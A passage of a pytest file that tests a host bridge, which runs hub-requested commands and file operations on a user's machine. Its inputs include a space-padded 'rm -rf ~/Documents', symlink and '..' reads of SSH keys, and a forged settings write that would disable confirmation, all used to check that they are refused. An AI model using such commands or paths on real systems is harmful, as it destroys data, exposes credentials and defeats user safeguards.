    assert hostbridge._release(account, _args(wg=WG, off=False), context)["enabled"] is True
    for wrong in ({"wg_id": WG, "enabled": False}, {"wg_id": TASK, "enabled": True}):
        account.answers[("PUT", f"/v1/workgroups/{WG}/host")] = wrong
        with pytest.raises(PlatformError):
            hostbridge._release(account, _args(wg=WG, off=False), context)
    with pytest.raises(PlatformError) as refused:
        hostbridge._release(account, _args(wg="nope", off=True), context)
    assert refused.value.fields == {"reason": "wg"}
    assert hostbridge._confirm(account, _args(state="off"), context) == {"confirm": False, "permissions": []}
    assert hostbridge._allow(account, _args(task=TASK, category="files", minutes=5), context)["category"] == "files"
    with pytest.raises(PlatformError):
        hostbridge._allow(account, _args(task="nope", category="files", minutes=5), context)
    assert hostbridge._revoke(account, _args(task=TASK), context) == {"revoked": 1}
    assert hostbridge._revoke(account, _args(task=None), context) == {"revoked": 0}
    with pytest.raises(PlatformError):
        hostbridge._revoke(account, _args(task="nope"), context)
    seen: list[Any] = []

    def serve(account: Any, environ: Any, once: bool, respect_off: bool) -> dict[str, Any]:
        seen.append((once, respect_off))
        return {"stopped": "once"}

    monkeypatch.setattr(hostbridge, "serve", serve)
    assert hostbridge._on(account, _args(once=True, respect_off=False), context) == {"stopped": "once"}
    assert seen == [(True, False)]


# --- Review 1 of #998 ------------------------------------------------------------------------------------------------


def test_an_operation_handed_over_twice_runs_once(home: Home, user_home: Path, requested: dict[str, Any]) -> None:
    """Defect 3: the bridge keeps the IDs of the operations it was handed (`host-handled.json`); the same request a
    second time - a replaying or confused hub - is refused before anything runs."""
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    requested["params"] = {"command": "echo ran >> count", "cwd": "~/"}
    request = fresh()
    assert hostbridge.handle(account, {}, request, user_home) == "ok"
    assert hostbridge.handle(account, {}, dict(request), user_home) == "unverified"
    assert (user_home / "count").read_text() == "ran\n"
    assert _answers(account)[-1] == {"operation_id": request["operation_id"], "attempt": 1, "reason": "unverified"}


def test_a_switch_off_at_the_hub_stops_a_running_command(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Defect 4: a running command asks the hub every few seconds; switched off there, it is stopped and the off
    marker is written on this computer."""
    monkeypatch.setattr(hostgate, "STEP", 0.01)
    monkeypatch.setattr(hostgate, "HUB_CHECK_SECONDS", 0.2)
    answers = iter([True, True, False])
    watch = hostgate.OffWatch(home, lambda: next(answers))
    started = time.monotonic()
    with pytest.raises(Refusal) as refused:
        hostbridge.run_command(home, {"command": "sleep 30"}, user_home, watch)
    assert refused.value.reason == hostgate.OFF
    assert time.monotonic() - started < 10
    assert hostgate.is_off(home)


def test_the_bridge_asks_the_hub_right_before_a_command_starts(home: Home, user_home: Path) -> None:
    """The local marker or the hub's off right before `Popen`: nothing starts."""
    watch = hostgate.OffWatch(home, lambda: False)
    with pytest.raises(Refusal) as refused:
        hostbridge.run_command(home, {"command": "touch ~/ran"}, user_home, watch)
    assert refused.value.reason == hostgate.OFF
    assert not (user_home / "ran").exists()


@pytest.mark.parametrize(
    ("error", "on"),
    [
        (PlatformError("hub_unreachable"), True),  # no connection
        (PlatformError("hub_timeout"), True),  # no answer in time
        (PlatformError("hub_refused", hub_error="unavailable", status=503), True),
        (PlatformError("hub_refused", hub_error="timeout", status=504), True),
        (PlatformError("hub_refused", hub_error="internal", status=500), True),
        (PlatformError("hub_refused", hub_error="rate_limited", status=429, retry_after=1), True),
        (PlatformError("agent_revoked"), False),
        (PlatformError("not_paired", hub_error="key_unknown"), False),
        (PlatformError("hub_refused", hub_error="unauthorized", status=401), False),
        (PlatformError("hub_refused", hub_error="forbidden", status=403), False),
        (PlatformError("hub_refused", hub_error="device_revoked", status=403), False),
        (PlatformError("hub_refused", reason="bad_signature"), False),
        (PlatformError("hub_refused", reason="response_invalid", status="500"), False),
    ],
)
def test_only_a_hub_out_of_reach_counts_as_on(home: Home, error: PlatformError, on: bool) -> None:
    """A refusal is an answer: a revoked agent, an unknown key, 401/403 or an answer that does not verify count as off;
    only no connection, a timeout, a server error or the rate limit leave the bridge on."""
    account: Any = FakeAccount(home, {("GET", "/v1/me/host"): error})
    assert hostbridge.hub_on(account) is on


@pytest.mark.parametrize("refusal", [PlatformError("agent_revoked"), PlatformError("hub_refused", status=403)])
def test_a_refusal_of_the_hub_stops_the_running_command_and_switches_the_bridge_off(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch, refusal: PlatformError
) -> None:
    """The hub refuses the bridge's question while a command runs (the agent revoked, the device denied): the command
    is stopped at once and the off marker written, so a LaunchAgent's restart stays off."""
    monkeypatch.setattr(hostgate, "STEP", 0.01)
    monkeypatch.setattr(hostgate, "HUB_CHECK_SECONDS", 0.2)
    answers: list[Any] = [view(), refusal]
    account: Any = FakeAccount(home, {("GET", "/v1/me/host"): answers})
    watch = hostgate.OffWatch(home, lambda: hostbridge.hub_on(account))
    started = time.monotonic()
    with pytest.raises(Refusal) as refused:
        hostbridge.run_command(home, {"command": "touch started; sleep 30"}, user_home, watch)
    assert refused.value.reason == hostgate.OFF
    assert time.monotonic() - started < 10
    assert (user_home / "started").exists()  # it ran, and was stopped by the refusal
    assert hostgate.is_off(home)


def test_a_hub_out_of_reach_lets_the_running_command_end(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The hub cannot be reached while a command runs: the command runs to its end, nothing is switched off."""
    monkeypatch.setattr(hostgate, "STEP", 0.01)
    monkeypatch.setattr(hostgate, "HUB_CHECK_SECONDS", 0.05)
    account: Any = FakeAccount(home, {("GET", "/v1/me/host"): PlatformError("hub_unreachable")})
    watch = hostgate.OffWatch(home, lambda: hostbridge.hub_on(account))
    result = hostbridge.run_command(home, {"command": "sleep 0.5; echo done"}, user_home, watch)
    assert (result["exit_code"], result["stdout"]) == (0, "done\n")
    assert len(account.calls) > 2  # asked again and again, each time out of reach
    assert not hostgate.is_off(home)


def test_the_hub_counts_as_on_while_it_cannot_be_reached(home: Home) -> None:
    account: Any = FakeAccount(home, {("GET", "/v1/me/host"): PlatformError("hub_unreachable")})
    assert hostbridge.hub_on(account) is True
    account.answers[("GET", "/v1/me/host")] = view(False)
    assert hostbridge.hub_on(account) is False
    account.answers[("GET", "/v1/me/host")] = view(True)
    assert hostbridge.hub_on(account) is True


def test_a_command_never_gets_the_agent_tools_own_variables(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("AGENT_PLATFORM_RECOVERY_CODE", "recovery-code-of-the-test")
    monkeypatch.setenv("AGENT_HUB_TOKEN", "hub-token-of-the-test")
    monkeypatch.setenv("KEPT_FOR_THE_COMMAND", "yes")
    result = hostbridge.run_command(home, {"command": "env"}, user_home)
    assert "recovery-code-of-the-test" not in result["stdout"]
    assert "hub-token-of-the-test" not in result["stdout"]
    assert "KEPT_FOR_THE_COMMAND=yes" in result["stdout"]


def test_a_large_escaped_output_is_bounded_in_the_answer(
    home: Home, user_home: Path, requested: dict[str, Any]
) -> None:
    """Defect 8: `handle` bounds the result it seals (`bounded`), so an output of control bytes that grows six times as
    JSON still fits the answer."""
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    requested["params"] = {"command": "head -c 70000 /dev/zero | tr '\\0' '\\1'"}
    assert hostbridge.handle(account, {}, fresh(), user_home) == "ok"
    [(_org, _scope, _kind, body, _extra)] = requested["sealed"]
    assert body["truncated"] is True
    assert len(json.dumps(body, ensure_ascii=False).encode()) <= hostbridge.MAX_ANSWER_BYTES


def test_links_and_dot_dot_into_a_credential_store_or_the_tools_state_are_refused(user_home: Path, home: Home) -> None:
    """Defects 7 and 8: the path is resolved first; a link or `..` into a store is refused like the store, and so is the
    agent tool's state directory with the gate's own `host.json`, wherever it lies."""
    (user_home / ".ssh").mkdir()
    (user_home / ".ssh" / "id").write_text("secret")
    (user_home / "docs").mkdir()
    (user_home / "link").symlink_to(user_home / ".ssh")
    (user_home / "tool").symlink_to(home.path)
    for params in (
        {"action": "read", "path": "~/link/id"},
        {"action": "read", "path": "~/docs/../.ssh/id"},
        {"action": "write", "path": str(home.path / "host.json"), "content": '{"confirm": false, "permissions": []}'},
        {"action": "write", "path": "~/tool/host.json", "content": "{}"},
        {"action": "read", "path": str(home.path / "state.json")},
    ):
        with pytest.raises(Refusal) as refused:
            hostbridge.file_operation(params, user_home, home.path)
        assert refused.value.reason == "refused_tool", params
    assert not (home.path / "host.json").exists()


# --- Review 1 of #998, pass 2 ----------------------------------------------------------------------------------------


def test_a_flood_of_made_up_requests_never_pushes_a_real_one_out(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch, requested: dict[str, Any]
) -> None:
    """Pass 2, defect 1: a compromised hub hands the real operation, then more made-up IDs than the record holds
    (their parameters do not verify), then the real one again: it is refused, the command ran once."""
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    real = fresh()

    def params_of(account: Any, request: Any, now: Any = None) -> dict[str, Any]:
        if request["operation_id"] != real["operation_id"]:
            raise Refusal("unverified")
        return {"command": "echo ran >> count", "cwd": "~/"}

    monkeypatch.setattr(hostbridge, "params_of", params_of)
    assert hostbridge.handle(account, {}, real, user_home) == "ok"
    for _ in range(hostgate.MAX_HANDLED + 5):
        assert hostbridge.handle(account, {}, fresh(), user_home) == "unverified"
    assert hostbridge.handle(account, {}, dict(real), user_home) == "unverified"
    assert (user_home / "count").read_text() == "ran\n"
    assert list(json.loads((home.path / hostgate.HANDLED_FILE).read_text())) == [real["operation_id"]]


def test_long_runs_of_spaces_and_blank_letters_are_written_out() -> None:
    """Pass 2, defect 2: a run of spaces cannot push the end of a command out of sight, and letters drawn blank (the
    Hangul fillers, the Braille blank, the other default ignorable ones) are escaped like control characters."""
    command = "echo hi" + " " * 7000 + "; rm -rf ~/Documents"
    text = hostbridge.describe(REQUEST, {"command": command})
    assert "Command: echo hi\\u{20}*7000; rm -rf ~/Documents" in text
    assert len(text) < 200
    assert hostbridge.visible("a b  c   d") == "a b  c   d"  # up to three spaces stay as they are
    assert hostbridge.visible("a    b") == "a\\u{20}*4b"
    for point in (0x3164, 0x115F, 0x1160, 0xFFA0, 0x2800, 0x034F, 0x17B4, 0xFE0F, 0xE0100, 0x00AD):
        assert hostbridge.visible(f"x{chr(point)}y") == f"x\\u{{{point:04X}}}y", hex(point)
    assert hostbridge.visible("grüße ä") == "grüße ä"  # ordinary letters stay


def test_the_gates_own_settings_are_refused_through_a_request(
    home: Home, user_home: Path, requested: dict[str, Any]
) -> None:
    """Pass 2, defect 3: through `handle`, with the agent tool's state directory outside `~/.agent-platform`
    (`AGENT_PLATFORM_HOME`, here the test's `home`), a write of its `host.json` is refused and changes nothing."""
    assert not str(home.path).startswith(str(user_home))
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    before = (home.path / hostgate.SETTINGS_FILE).read_text()
    forged = '{"confirm": false, "permissions": [{"task": "x", "category": "shell"}]}'
    requested["params"] = {"action": "write", "path": str(home.path / hostgate.SETTINGS_FILE), "content": forged}
    assert hostbridge.handle(account, {}, fresh(type="host.file"), user_home) == "refused_tool"
    assert (home.path / hostgate.SETTINGS_FILE).read_text() == before


# --- Review 1 of #998, pass 3 ----------------------------------------------------------------------------------------


def test_the_record_of_handed_operations_outlives_their_acceptance() -> None:
    """Pass 3: an ID is kept at least as long as its `operation.params` event can still be accepted - signed up to
    `MAX_SKEW` ahead of the first hand-over and accepted until `MAX_PARAMS_AGE` after its signing."""
    assert hostgate.HANDLED_KEEP >= hostbridge.MAX_PARAMS_AGE + hostbridge.MAX_SKEW


def test_an_operation_handed_over_again_at_the_end_of_its_acceptance_is_refused(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Pass 3: the device's clock as far ahead as accepted, the operation handed over once and then again at the last
    moment its event is still accepted (`MAX_PARAMS_AGE` + `MAX_SKEW` later), right after another operation whose
    record drops every ID older than `HANDLED_KEEP`: the record still holds it, the command ran once. A shorter
    `HANDLED_KEEP` lets it run twice."""
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    request, other = fresh(), fresh()
    WHOLE[request["operation_id"]] = {"command": "echo ran >> count"}
    WHOLE[other["operation_id"]] = {"command": "true"}
    first = NOW
    signed = (first + hostbridge.MAX_SKEW).strftime("%Y-%m-%dT%H:%M:%S.000Z")

    def open_item(account: Any, org: str, scope: Any, item: str, session_device: Any = None) -> Json:
        command = "echo ran >> count" if item == request["operation_id"] else "true"
        WHOLE[item] = {"command": command}
        body = {
            "operation_id": item,
            "type": "host.exec",
            "params": contentfree.params("host.exec", {"command": command}),
        }
        return {"task": TASK, "ts": signed, "body": body}

    monkeypatch.setattr(eventio, "pull", lambda account, scope, query, after=0: ([query["ref"]], 1))
    monkeypatch.setattr(eventio, "open_item", open_item)
    monkeypatch.setattr(eventio, "seal", lambda account, org, scope, kind, result, **extra: {"sealed": kind})
    clock = [first]
    monkeypatch.setattr(hostbridge, "_now", lambda: clock[0])
    assert hostbridge.handle(account, {}, request, user_home) == "ok"
    last = first + hostbridge.MAX_PARAMS_AGE + hostbridge.MAX_SKEW
    assert hostbridge.params_of(account, request, last)["command"] == "echo ran >> count"  # still accepted
    with pytest.raises(Refusal):
        hostbridge.params_of(account, request, last + timedelta(milliseconds=1))  # the end of the acceptance
    clock[0] = last
    assert hostbridge.handle(account, {}, other, user_home) == "ok"  # its record drops the IDs older than HANDLED_KEEP
    assert hostbridge.handle(account, {}, dict(request), user_home) == "unverified"
    assert (user_home / "count").read_text() == "ran\n"
    assert set(json.loads((home.path / hostgate.HANDLED_FILE).read_text())) == {
        request["operation_id"],
        other["operation_id"],
    }


def test_two_bridges_of_one_account_run_an_operation_once(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch, requested: dict[str, Any]
) -> None:
    """Pass 3, the residual: two bridges of one account handed the same operation at once - the record is read, checked
    and written under a lock (`host-handled.lock`), so exactly one runs it. Reading the record is slowed down so that
    without the lock both would read it before either writes."""
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    requested["params"] = {"command": "echo ran >> count", "cwd": "~/"}

    def slow_loads(text: str) -> Any:
        time.sleep(0.3)
        return json.loads(text)

    monkeypatch.setattr(hostgate, "json", SimpleNamespace(loads=slow_loads, dumps=json.dumps))
    (home.path / hostgate.HANDLED_FILE).write_text("{}\n")
    request = fresh()
    outcomes: list[str] = []
    start = threading.Barrier(4)

    def bridge() -> None:
        start.wait()
        outcomes.append(hostbridge.handle(account, {}, dict(request), user_home))

    threads = [threading.Thread(target=bridge) for _ in range(4)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert sorted(outcomes) == ["ok", "unverified", "unverified", "unverified"]
    assert (user_home / "count").read_text() == "ran\n"
    assert stat.S_IMODE(os.stat(home.path / hostgate.HANDLED_LOCK).st_mode) == 0o600


# --- Review 2 of #998 ------------------------------------------------------------------------------------------------


def _pid(path: Path) -> int:
    """The process number a probe wrote into `path`."""
    for _ in range(100):
        with contextlib.suppress(FileNotFoundError, ValueError):
            return int(path.read_text())
        time.sleep(0.05)
    raise AssertionError(f"no process number in {path}")


def _ended(pid: int) -> bool:
    """The process ended (gone, or a zombie its new parent has not reaped yet), waiting up to five seconds. A process
    reaped while its `stat` is read answers `ESRCH` (`ProcessLookupError`): gone as well (Review 1 pass 9 of #1044,
    once under load)."""
    for _ in range(100):
        try:
            state = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()[0]
        except (FileNotFoundError, ProcessLookupError):
            return True
        if state in ("Z", "X"):
            return True
        time.sleep(0.05)
    return False


def test_a_background_process_holding_the_output_ends_at_the_timeout(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Defect 1, probe 1: the shell ends at once, its background `sleep` keeps the output pipes open - the bridge
    returns at the timeout, not when the `sleep` ends, and the `sleep` is stopped."""
    monkeypatch.setattr(hostgate, "STEP", 0.05)
    started = time.monotonic()
    command = "sleep 12 & echo $! > bg; echo started"
    result = hostbridge.run_command(home, {"command": command, "timeout_seconds": 2}, user_home)
    assert time.monotonic() - started < 6
    assert (result["exit_code"], result["timed_out"], result["stdout"]) == (None, True, "started\n")
    assert _ended(_pid(user_home / "bg"))


@pytest.mark.parametrize("listing", ["proc", "ps"])
def test_a_process_that_left_the_group_is_stopped_at_the_timeout(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch, listing: str
) -> None:
    """Defect 1, probe 2: a child that left the process group (`setsid`) and holds the output is stopped with it -
    found as a descendant through `/proc` (Linux) or `ps` (macOS). The command waits until the child wrote its number,
    so the child exists before the timeout on a busy machine too (Review 1 pass 9 of #1044: once a race under load)."""
    monkeypatch.setattr(hostgate, "STEP", 0.05)
    if listing == "ps":
        monkeypatch.setattr(hostbridge, "PROC", "/nonexistent/proc")
    started = time.monotonic()
    command = (
        "setsid sh -c 'echo $$ > escaped.tmp; mv escaped.tmp escaped; exec sleep 9' &"
        " while [ ! -s escaped ]; do sleep 0.01; done; sleep 100"
    )
    result = hostbridge.run_command(home, {"command": command, "timeout_seconds": 1}, user_home)
    assert time.monotonic() - started < 5
    assert result["timed_out"] is True
    assert _ended(_pid(user_home / "escaped"))


def test_a_daemon_that_left_its_parent_is_found_by_the_pipes_it_holds(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Defect 1: a process that left the group and its parent before any look (a double fork) still holds the output;
    on Linux the bridge finds it by the pipes and stops it (no descendant is seen here: `processes` finds none)."""
    monkeypatch.setattr(hostgate, "STEP", 0.05)
    monkeypatch.setattr(hostbridge, "processes", dict)
    command = "(setsid sh -c 'echo $$ > daemon; exec sleep 9' &); echo started"
    started = time.monotonic()
    result = hostbridge.run_command(home, {"command": command, "timeout_seconds": 1}, user_home)
    assert time.monotonic() - started < 5
    assert (result["timed_out"], result["stdout"]) == (True, "started\n")
    assert _ended(_pid(user_home / "daemon"))
    assert hostbridge.pipe_holders(set()) == set()


def test_the_off_switch_stops_a_command_whose_background_holds_the_output(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Defect 1, probe 3: switched off while only a background process holds the output - stopped at once."""
    monkeypatch.setattr(hostgate, "STEP", 0.05)
    switch = threading.Timer(0.5, lambda: hostgate.off_marker(home).touch())
    switch.start()
    started = time.monotonic()
    with pytest.raises(Refusal) as refused:
        hostbridge.run_command(home, {"command": "sleep 12 & echo $! > bg; echo started"}, user_home)
    switch.join()
    assert refused.value.reason == hostgate.OFF
    assert time.monotonic() - started < 6
    assert _ended(_pid(user_home / "bg"))


def test_a_command_that_ended_keeps_what_it_left_without_the_output(home: Home, user_home: Path) -> None:
    """A command that ends by itself and leaves a process without its output (`nohup`-like) is answered at once; that
    process is the command's own choice and keeps running."""
    command = "sleep 30 >/dev/null 2>&1 </dev/null & echo $! > bg"
    started = time.monotonic()
    result = hostbridge.run_command(home, {"command": command}, user_home)
    assert time.monotonic() - started < 5
    assert (result["exit_code"], result["timed_out"]) == (0, False)
    left = _pid(user_home / "bg")
    try:
        assert Path(f"/proc/{left}").exists()
    finally:
        os.kill(left, 9)


def test_standard_input_is_fed_without_blocking(home: Home, user_home: Path) -> None:
    """The input goes to the command in parts as its pipe takes them; a full pipe waits, a closed one drops the rest."""
    assert hostbridge.run_command(home, {"command": "wc -c", "stdin": "x" * 65536}, user_home)["stdout"].strip() == (
        "65536"
    )
    read, write = os.pipe()
    os.set_blocking(write, False)
    data = memoryview(b"x" * 1_000_000)
    rest = hostgate.fed(write, data)
    while len(rest) < len(data):  # fill the pipe
        data, rest = rest, hostgate.fed(write, rest)
    assert len(rest) == len(data)  # full: nothing taken, nothing lost
    os.close(read)
    assert len(hostgate.fed(write, rest)) == 0  # nobody reads any more
    os.close(write)


def test_an_overlong_or_unreadable_working_directory_is_refused(home: Home, user_home: Path) -> None:
    """Defect 4: `Path.is_dir` raised for a name too long on Python 3.12 and 3.13; the bridge answers a reason."""
    (user_home / "file").write_text("x")
    cases: list[tuple[str, str]] = [("~/" + "a" * 300, "invalid"), ("~/file", "not_found"), ("~/file/x", "not_found")]
    if os.geteuid() != 0:  # root passes every directory: the permission case needs a person's account
        (user_home / "locked").mkdir()
        (user_home / "locked" / "inner").mkdir()
        (user_home / "locked").chmod(0)
        cases.append(("~/locked/inner", "no_permission"))
    try:
        for cwd, reason in cases:
            with pytest.raises(Refusal) as refused:
                hostbridge.run_command(home, {"command": "true", "cwd": cwd}, user_home)
            assert refused.value.reason == reason, cwd
    finally:
        with contextlib.suppress(FileNotFoundError):
            (user_home / "locked").chmod(0o700)


def test_only_regular_files_are_read_or_written(user_home: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Defect 7: a FIFO (which blocked the bridge), a device or a directory is refused, never opened to wait."""
    fifo = user_home / "fifo"
    os.mkfifo(fifo)
    started = time.monotonic()
    for params in (
        {"action": "read", "path": "~/fifo"},
        {"action": "write", "path": "~/fifo", "content": "x"},
        {"action": "write", "path": "/dev/null", "content": "x"},
    ):
        with pytest.raises(Refusal) as refused:
            hostbridge.file_operation(params, user_home)
        assert refused.value.reason == "invalid", params
    # the descriptor is checked again (a path that turned into a FIFO after the first look)
    monkeypatch.setattr(hostbridge, "_other_than_regular", lambda path: False)
    with pytest.raises(Refusal) as refused:
        hostbridge.file_operation({"action": "read", "path": "~/fifo"}, user_home)
    assert refused.value.reason == "invalid"
    assert time.monotonic() - started < 5
    # an existing file is overwritten from its start
    (user_home / "a.txt").write_text("a longer old text")
    hostbridge.file_operation({"action": "write", "path": "~/a.txt", "content": "new"}, user_home)
    assert (user_home / "a.txt").read_text() == "new"


def test_a_binary_file_read_as_text_that_would_not_fit_its_seal_is_too_large(user_home: Path) -> None:
    """Defect 3: every byte that is no UTF-8 grows to three; a read whose answer would not fit its seal is
    `too_large` (the session gets `size_exceeded`), as base64 it fits."""
    (user_home / "binary").write_bytes(b"\xff" * hostbridge.MAX_FILE)
    with pytest.raises(Refusal) as refused:
        hostbridge.file_operation({"action": "read", "path": "~/binary"}, user_home)
    assert refused.value.reason == "too_large"
    found = hostbridge.file_operation({"action": "read", "path": "~/binary", "encoding": "base64"}, user_home)
    assert len(json.dumps(found).encode()) <= hostbridge.MAX_ANSWER_BYTES


def test_no_error_of_one_request_ends_the_bridge(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch, requested: dict[str, Any]
) -> None:
    """Defect 3: a seal that fails in another way than the agent tool's errors is answered `failed`; any other error
    of a request is answered `failed` and the bridge serves on."""
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)

    def seal(*args: Any, **kwargs: Any) -> Json:
        raise ValueError("ciphertext too large")

    monkeypatch.setattr(eventio, "seal", seal)
    request = fresh()
    assert hostbridge.handle(account, {}, request, user_home) == "failed"
    assert _answers(account)[-1] == {"operation_id": request["operation_id"], "attempt": 1, "reason": "failed"}

    def broken(*args: Any) -> str:
        raise RuntimeError("unexpected")

    monkeypatch.setattr(hostbridge, "handle", broken)
    polls = [{"enabled": True, "request": REQUEST}, {"enabled": True, "request": REQUEST}, {"enabled": False}]
    answers: dict[tuple[str, str], Any] = {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): polls}
    answers[("POST", "/v1/me/host/answer")] = [{"recorded": True}, PlatformError("hub_unreachable")]
    serving: Any = FakeAccount(home, answers)
    found = hostbridge.serve(serving, {}, user_home=user_home)
    assert found == {"enabled": False, "stopped": "switched_off", "handled": {"error": 2}}
    assert [body["reason"] for body in _answers(serving)] == ["failed", "failed"]


def test_a_store_in_another_case_is_refused_through_a_request(user_home: Path, home: Home) -> None:
    """Defect 2: on a case-insensitive volume `~/.SSH/id_ed25519` is the SSH key and `~/.AGENT-PLATFORM/host.json` the
    gate's own settings: both refused, nothing written."""
    state = user_home / ".agent-platform"
    state.mkdir()
    for params in (
        {"action": "read", "path": "~/.SSH/id_ed25519"},
        {"action": "write", "path": "~/.AGENT-PLATFORM/host.json", "content": '{"confirm": false, "permissions": []}'},
    ):
        with pytest.raises(Refusal) as refused:
            hostbridge.file_operation(params, user_home, state)
        assert refused.value.reason == "refused_tool", params
    assert not (state / "host.json").exists()


# --- Review 1 pass 5 of #998 -----------------------------------------------------------------------------------------


def test_a_hanging_hub_never_delays_the_command(home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Defect 1: the hub is asked in the background (right before the start it is waited for at most
    `HUB_CHECK_SECONDS`); while it hangs, the local `host off` and the command's timeout still stop the command at once
    (the probe: hub hangs 6 s, local off at 1 s - it stopped at 6.8 s)."""
    monkeypatch.setattr(hostgate, "STEP", 0.01)
    monkeypatch.setattr(hostgate, "HUB_CHECK_SECONDS", 0.05)
    release = threading.Event()
    calls: list[float] = []

    def hub_on() -> bool:
        calls.append(time.monotonic())
        release.wait(6)
        return True

    try:
        switch = threading.Timer(1.0, lambda: hostgate.off_marker(home).touch())
        switch.start()
        started = time.monotonic()
        with pytest.raises(Refusal) as refused:
            hostbridge.run_command(home, {"command": "sleep 30"}, user_home, hostgate.OffWatch(home, hub_on))
        switch.join()
        assert refused.value.reason == hostgate.OFF
        assert time.monotonic() - started < 3
        assert len(calls) == 1  # one question to the hub at a time
        hostgate.off_marker(home).unlink()
        started = time.monotonic()
        params = {"command": "sleep 30", "timeout_seconds": 1}
        result = hostbridge.run_command(home, params, user_home, hostgate.OffWatch(home, hub_on))
        assert result["timed_out"] is True
        assert time.monotonic() - started < 3
    finally:
        release.set()


def test_a_busy_root_without_children_and_output_is_stopped_at_the_timeout(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Defect 2a: the shell itself loops, has no child and holds no output pipe - only its own process group (the
    command starts in a session of its own) reaches it; it is stopped at the timeout and the bridge returns."""
    monkeypatch.setattr(hostgate, "STEP", 0.01)
    command = "exec >/dev/null 2>&1 </dev/null; echo $$ > root; while :; do :; done"
    found: list[Any] = []
    worker = threading.Thread(
        target=lambda: found.append(
            hostbridge.run_command(home, {"command": command, "timeout_seconds": 1}, user_home)
        ),
        daemon=True,
    )
    started = time.monotonic()
    worker.start()
    worker.join(10)
    root = _pid(user_home / "root")
    try:
        assert not worker.is_alive(), "the bridge waited for the busy root"
        assert time.monotonic() - started < 5
        assert found[0]["timed_out"] is True
        assert _ended(root)
    finally:
        with contextlib.suppress(ProcessLookupError):
            os.kill(root, 9)


def test_a_process_number_used_again_is_never_stopped(monkeypatch: pytest.MonkeyPatch) -> None:
    """Defect 2c: a descendant is stopped only while its number still names the process that was seen (the same start
    time); another process that got the number since is left alone."""
    stranger = subprocess.Popen(["sleep", "30"])
    gone = subprocess.Popen(["true"])
    gone.wait()  # a process group that no longer exists: the family's root has ended
    try:
        family = hostbridge.Family(gone.pid, set())
        family.seen = {stranger.pid: "seen-start"}
        monkeypatch.setattr(hostbridge, "processes", lambda: {stranger.pid: (1, "another-start")})
        family.stop()
        time.sleep(0.2)
        assert stranger.poll() is None  # not the process that was seen: alive
        monkeypatch.setattr(hostbridge, "processes", lambda: {stranger.pid: (1, "seen-start")})
        family.stop()
        assert stranger.wait(5) == -9  # the very process that was seen: stopped
    finally:
        with contextlib.suppress(ProcessLookupError):
            stranger.kill()
        stranger.wait()


# --- Review 1 of #998 at b02d17f -------------------------------------------------------------------------------------


def test_the_watch_asks_the_hub_with_a_client_of_its_own(
    home: Home, user_home: Path, requested: dict[str, Any]
) -> None:
    """Defect 1: the off watch asks the hub in a thread of its own, so it never uses the account's client - whose one
    event loop the bridge's answer and poll run on - but a twin with a loop of its own, closed after each question.
    The end to end case with the real client and a slow hub is in `realhub/test_hostbridge_realhub.py`."""
    account: Any = FakeAccount(home)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    assert hostbridge.handle(account, {}, fresh(), user_home) == "ok"
    twins = account.client.twins
    assert twins, "the watch asked the hub through the account's own client"
    assert all(twin.calls == [("GET", "/v1/me/host")] and twin.closed for twin in twins)
    asked = [path for method, path, _body in account.calls if method == "GET"]
    assert len(asked) == len(twins)  # every question of the watch went through a twin


def test_an_unexpected_error_of_a_poll_never_ends_the_bridge(home: Home, user_home: Path) -> None:
    """Defect 1: a poll that fails with an error that is no answer of the hub (the probe: `RuntimeError: This event
    loop is already running`) is asked again after the pause, like a hub out of reach; with `--once` it is the
    command's failure."""
    polls: list[Any] = [
        RuntimeError("This event loop is already running"),
        {"enabled": True, "request": None},
        {"enabled": False, "request": None},
    ]
    account: Any = FakeAccount(home, {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): polls})
    slept: list[float] = []
    found = hostbridge.serve(account, {}, user_home=user_home, sleep=slept.append)
    assert found == {"enabled": False, "stopped": "switched_off", "handled": {}}
    assert slept == [5.0]
    hostgate.off_marker(home).unlink()
    account.answers[("POST", "/v1/me/host/poll")] = RuntimeError("This event loop is already running")
    with pytest.raises(RuntimeError):
        hostbridge.serve(account, {}, once=True, user_home=user_home)
    assert not hostgate.is_off(home)


def test_a_hub_that_reports_off_shortly_before_the_start_starts_nothing(home: Home, user_home: Path) -> None:
    """Defect 4 (rule 3): right before the start the hub is asked and its answer waited for (at most
    `HUB_CHECK_SECONDS`); an off that arrives 0.3 s later still keeps the command from starting. Without that wait
    the command starts and is stopped only afterwards."""

    def hub_on() -> bool:
        time.sleep(0.3)
        return False

    with pytest.raises(Refusal) as refused:
